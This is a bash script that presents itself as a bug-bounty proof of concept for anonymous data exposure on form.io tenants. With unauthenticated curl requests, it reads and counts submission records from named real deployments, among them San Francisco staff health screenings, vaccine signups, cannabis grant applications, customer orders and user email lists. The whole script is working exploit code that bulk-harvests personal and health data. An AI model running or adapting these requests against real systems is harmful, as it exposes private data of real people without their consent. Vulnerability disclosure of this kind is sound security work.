#!/usr/bin/env bash
# Form.io — anonymous PII exposure PoC
# Scope: *.form.io wildcard. Read-only GET requests, no authentication.
set -euo pipefail

line() { printf '\n=== %s ===\n' "$*"; }

line "1. Public access matrix (sfds.form.io)"
curl -s https://sfds.form.io/access | jq '.roles.anonymous'

line "2. Forms whose Read All rule exists (discovery)"
curl -s https://sfds.form.io/access \
  | jq -r '.forms | to_entries[]
      | select(.value.submissionAccess[]?.type=="read_all")
      | .value.path' | head -20

line "3. Anonymous read: SF staff health screening (first record)"
curl -s 'https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1' \
  | jq '.[0].data'

line "4. Count health-screening records (limit caps at 1000)"
total=0
for skip in 0 1000 2000 3000 4000 5000; do
  n=$(curl -s "https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000&skip=$skip" | jq 'length')
  echo "skip=$skip -> $n"
  total=$((total + n))
done
echo "TOTAL health records: $total"

line "5. Cannabis grant applicants (count + first record)"
curl -s 'https://sfds.form.io/cannabisgrantapplication/submission?limit=1000' \
  | jq '{count: length, first: .[0].data}'

line "6. Vaccine signups (first record)"
curl -s 'https://sfds.form.io/vaccine-signups/submission?limit=5' | jq '.[0].data'

line "7. s9.form.io users (name + email)"
curl -s 'https://s9.form.io/s9demouserform/submission?limit=5' | jq '.[0].data'

line "8. s9.form.io customer orders (address + phone)"
curl -s 'https://s9.form.io/hoe/order/submission?limit=5' | jq '.[0].data'

line "9. Northwestern lab PI data"
curl -s 'https://nufsmbsa.form.io/bsalabdatabase/submission?limit=5' | jq '.[0].data'

line "10. CareLogic user emails"
curl -s 'https://carelogic.form.io/user/submission?limit=10' | jq '.[].data'

line "Done"
echo "No x-jwt-token, cookies, or Authorization header were sent."
